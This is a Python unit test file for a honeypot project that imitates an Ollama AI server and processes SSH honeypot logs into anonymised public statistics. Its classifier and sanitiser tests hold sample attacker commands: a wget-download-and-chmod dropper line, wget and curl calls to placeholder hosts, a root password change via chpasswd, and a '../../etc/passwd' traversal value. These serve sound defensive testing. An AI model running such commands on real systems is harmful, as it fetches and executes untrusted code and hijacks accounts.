"""Run with:  python -m unittest discover tests
The traps are never started here and cannot be reached from outside."""

import ast
import json
import logging
import os
import socket
import sys
import tempfile
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)
from ai_trap import ollama_trap as trap          # noqa: E402
from pipeline import classify, public, store     # noqa: E402

T = "2026-12-24T10:%02d:00.000000Z"


def ssh(session, kind, minute=0, ip="192.0.2.1", **more):
    return {"eventid": "cowrie." + kind, "session": session, "timestamp": T % minute, "src_ip": ip, **more}


def ask(method, path, body=None):
    status, kind, parts = trap.respond(method, path, json.dumps(body).encode() if body is not None else b"")
    return status, kind, b"".join(parts)


class AiTrap(unittest.TestCase):
    def test_looks_like_ollama(self):
        self.assertEqual(ask("GET", "/"), (200, trap.TEXT, b"Ollama is running"))
        self.assertEqual(json.loads(ask("GET", "/api/version")[2]), {"version": trap.VERSION})
        self.assertEqual(len(json.loads(ask("GET", "/api/tags")[2])["models"]), 3)

    def test_answers_and_streams(self):
        body = {"model": "llama3.1:70b", "prompt": "What is 17 + 25?"}
        self.assertEqual(json.loads(ask("POST", "/api/generate", body | {"stream": False})[2])["response"], "42")
        status, kind, raw = ask("POST", "/api/generate", body)
        last = json.loads(raw.strip().split(b"\n")[-1])
        self.assertEqual((kind, last["done"]), (trap.NDJSON, True))

    def test_unknown_model_and_route(self):
        self.assertEqual(ask("POST", "/api/chat", {"model": "nope"})[0], 404)
        self.assertEqual(ask("GET", "/.env")[0], 404)

    def test_strange_input_never_crashes(self):
        bodies = [b"", b"{", b"[]", b"null", b"\xff\xfe", b"[" * 60000, b'{"model":' + b"9" * 9000 + b"}",
                  b'{"model":["x"],"messages":5}', b'{"model":"mistral:7b","messages":[1]}',
                  b'{"model":"mistral:7b","messages":[{"role":"system","content":{"a":1}}]}',
                  b'{"model":"mistral:7b","prompt":"\\ud800","system":[1]}']
        paths = ["/api/generate", "/api/chat", "/api/show", "/api/pull", "/api/push", "/api/create",
                 "/api/copy", "/api/delete", "/api/embed", "/v1/chat/completions", "/x"]
        for path in paths:
            for method in ("POST", "DELETE", "PUT"):
                for body in bodies:
                    status = trap.respond(method, path, body)[0]
                    json.dumps(trap.make_event("192.0.2.1", 1, method, path, "", body, status))

    def talk(self, raw):
        """Runs the network layer on one private socket pair."""
        ours, theirs = socket.socketpair()
        with ours, theirs:
            ours.sendall(raw)
            ours.shutdown(socket.SHUT_WR)
            trap.Handler.log = logging.getLogger("test-ai-trap")
            with self.assertLogs("test-ai-trap", "INFO") as seen:
                trap.Handler.log.info("start")
                trap.Handler(theirs, ("192.0.2.1", 5), None)
            theirs.shutdown(socket.SHUT_WR)
            answer = b""
            while part := ours.recv(65536):
                answer += part
        return answer, seen.output[1:]

    def test_network_layer(self):
        answer, log = self.talk(b"GET /api/version HTTP/1.1\r\nHost: x\r\nUser-Agent: bot\r\n\r\n")
        self.assertTrue(answer.startswith(b"HTTP/1.1 200 OK\r\n"))
        self.assertIn(b'{"version"', answer)
        self.assertIn('"user_agent": "bot"', log[0])
        body = b'{"model":"mistral:7b","prompt":"hi"}'
        answer, _ = self.talk(b"POST /api/generate HTTP/1.1\r\nContent-Length: %d\r\n\r\n%s" % (len(body), body))
        self.assertTrue(answer.endswith(b"\r\n0\r\n\r\n"))

    def test_does_not_reveal_python(self):
        for raw in (b"GET / HTTP/1.1\r\n\r\n", b"garbage\r\n\r\n", b"\x16\x03\x01\x02\r\n\r\n",
                    b"BREW / HTTP/1.1\r\n\r\n", b"POST / HTTP/1.1\r\nContent-Length: \xb2\r\n\r\n", b"GET / HTTP/9.9\r\n\r\n"):
            answer, _ = self.talk(raw)
            self.assertNotIn(b"python", answer.lower())
            self.assertNotIn(b"<html", answer.lower())
            self.assertNotIn(b"Server:", answer)

    def test_has_no_tools_for_outgoing_connections(self):
        """The trap may only import this short list, nothing that can call out."""
        with open(trap.__file__, encoding="utf-8") as f:
            tree = ast.parse(f.read())
        used = {a.name for n in ast.walk(tree) if isinstance(n, ast.Import) for a in n.names}
        used |= {n.module for n in ast.walk(tree) if isinstance(n, ast.ImportFrom)}
        self.assertEqual(used, {"hashlib", "json", "logging", "logging.handlers", "os", "re",
                                "threading", "time", "datetime", "http.server"})


class Rules(unittest.TestCase):
    def test_scan_or_attack(self):
        kind = classify.ai_kind
        self.assertEqual(kind("GET", "/api/tags", ""), "look")
        self.assertEqual(kind("GET", "/.env", ""), "look")
        self.assertEqual(kind("POST", "/api/chat?x=1", "{}"), "use")
        self.assertEqual(kind("POST", "/api/pull", "{}"), "change")
        self.assertEqual(kind("POST", "/api/push", '{"model":"../../etc/passwd"}'), "exploit")
        self.assertEqual((classify.ssh_level(0), classify.ssh_level(2)), ("scan", "attack"))

    def test_commands(self):
        found = classify.command_techniques("cd /tmp; wget http://192.0.2.7/a; chmod +x a; uname -a")
        self.assertEqual(found, {"T1059.004", "T1105", "T1222.002", "T1082"})
        for rule, _ in classify.COMMAND_RULES:
            self.assertIn(rule, classify.TECHNIQUES)

    def test_public_text_is_clean(self):
        dirty = ("wget http://203.0.113.9/x.sh; ping 203.0.113.9; ssh 2001:db8::7; mail joe@example.com; "
                 "echo 'ssh-rsa AAAAB3Nza joe@pc' ; echo \"root:Secret9\"|chpasswd; curl evil.example.xyz/a")
        text = classify.clean(dirty, 500)
        for secret in ("203.0", "2001:db8", "joe", "AAAAB3", "Secret9", "evil"):
            self.assertNotIn(secret, text)
        self.assertIn("bins.sh", classify.clean("chmod 777 bins.sh"))
        self.assertIn("10:22:31", classify.clean("date 10:22:31"))


class Pipeline(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.TemporaryDirectory()
        self.ssh_log = os.path.join(self.dir.name, "cowrie.json")
        self.ai_log = os.path.join(self.dir.name, "ai.json")
        self.db = store.connect(os.path.join(self.dir.name, "db"))
        store.import_geo(self.db, [("192.0.2.0", "192.0.2.127", "DE"), ("2001:db8::", "2001:db8::1", "US")])
        self.write(self.ssh_log, [])
        self.write(self.ai_log, [])

    def tearDown(self):
        self.db.close()
        self.dir.cleanup()

    def write(self, path, events, mode="w", end="\n"):
        with open(path, mode, encoding="utf-8", newline="\n") as f:
            f.write("".join(json.dumps(e) + "\n" for e in events)[:-1] + end if events else "")

    def collect(self):
        return store.collect(self.db, self.ssh_log, self.ai_log)

    def test_counts_every_line_once_also_after_rotation(self):
        self.write(self.ssh_log, [ssh("a", "session.connect"), ssh("a", "login.failed", username="root", password="1")])
        self.collect(); self.collect()
        self.write(self.ssh_log, [ssh("a", "login.failed", username="root", password="2")], "a")
        os.rename(self.ssh_log, self.ssh_log + ".2026-12-24")
        self.write(self.ssh_log, [ssh("b", "session.connect", 5, "192.0.2.200")])
        self.collect(); self.collect()
        data = public.build(self.db, "salt")
        self.assertEqual((data["ssh"]["logins"], data["ssh"]["attacks"], data["ssh"]["scans"]), (2, 1, 1))
        self.assertEqual({r["country"] for r in data["recent"]}, {"DE", "??"})

    def test_own_tests_are_not_counted(self):
        self.write(self.ssh_log, [ssh("a", "session.connect", ip="192.0.2.50"),
                                  ssh("a", "login.failed", ip="192.0.2.50", username="x", password="y")])
        store.collect(self.db, self.ssh_log, self.ai_log, ignore={"192.0.2.50"})
        self.assertEqual(public.build(self.db, "s")["ssh"]["visits"], 0)

    def test_countries_are_filled_in_later(self):
        self.db.execute("DELETE FROM geo")
        self.write(self.ssh_log, [ssh("a", "session.connect")])
        self.collect()
        store.import_geo(self.db, [("192.0.2.0", "192.0.2.127", "DE")])
        self.assertEqual(public.build(self.db, "s")["recent"][0]["country"], "DE")

    def test_half_written_and_broken_lines(self):
        self.write(self.ssh_log, [ssh("a", "session.connect")], end="")
        self.assertEqual(self.collect(), 0)
        self.assertEqual(public.build(self.db, "s")["ssh"]["visits"], 0)
        with open(self.ssh_log, "a", newline="\n") as f:
            f.write("\nnot json\n")
        self.assertEqual(self.collect(), 1)
        self.assertEqual(public.build(self.db, "s")["ssh"]["visits"], 1)

    def test_ai_visits_use_a_30_minute_window(self):
        def hit(minute, method="GET", path="/api/tags", body=b""):
            return trap.make_event("192.0.2.1", 1, method, path, "curl", body, 200, T % minute)
        self.write(self.ai_log, [hit(0), hit(10, "POST", "/api/chat", b"{}"), hit(55)])
        self.collect()
        data = public.build(self.db, "s")
        self.assertEqual((data["ai"]["attacks"], data["ai"]["scans"]), (1, 1))

    def test_public_data_has_no_ip_and_no_rare_password(self):
        events = []
        for i in range(1, 5):
            events += [ssh(f"s{i}", "session.connect", i, f"192.0.2.{i}"),
                       ssh(f"s{i}", "login.failed", i, f"192.0.2.{i}", username="root", password="123456"),
                       ssh(f"s{i}", "login.success", i, f"192.0.2.{i}", username="root", password=f"private{i}"),
                       ssh(f"s{i}", "command.input", i, f"192.0.2.{i}", input="ping 192.0.2.99")]
        self.write(self.ssh_log, events)
        self.collect()
        data = public.build(self.db, "salt", approved=["s1", "missing"])
        text = json.dumps(data)
        self.assertNotIn("192.0.2", text)
        self.assertNotIn("private", text)
        self.assertEqual(data["passwords"], [{"text": "123456", "n": 4}])
        self.assertEqual([len(r["steps"]) for r in data["replays"]], [1])


if __name__ == "__main__":
    unittest.main()
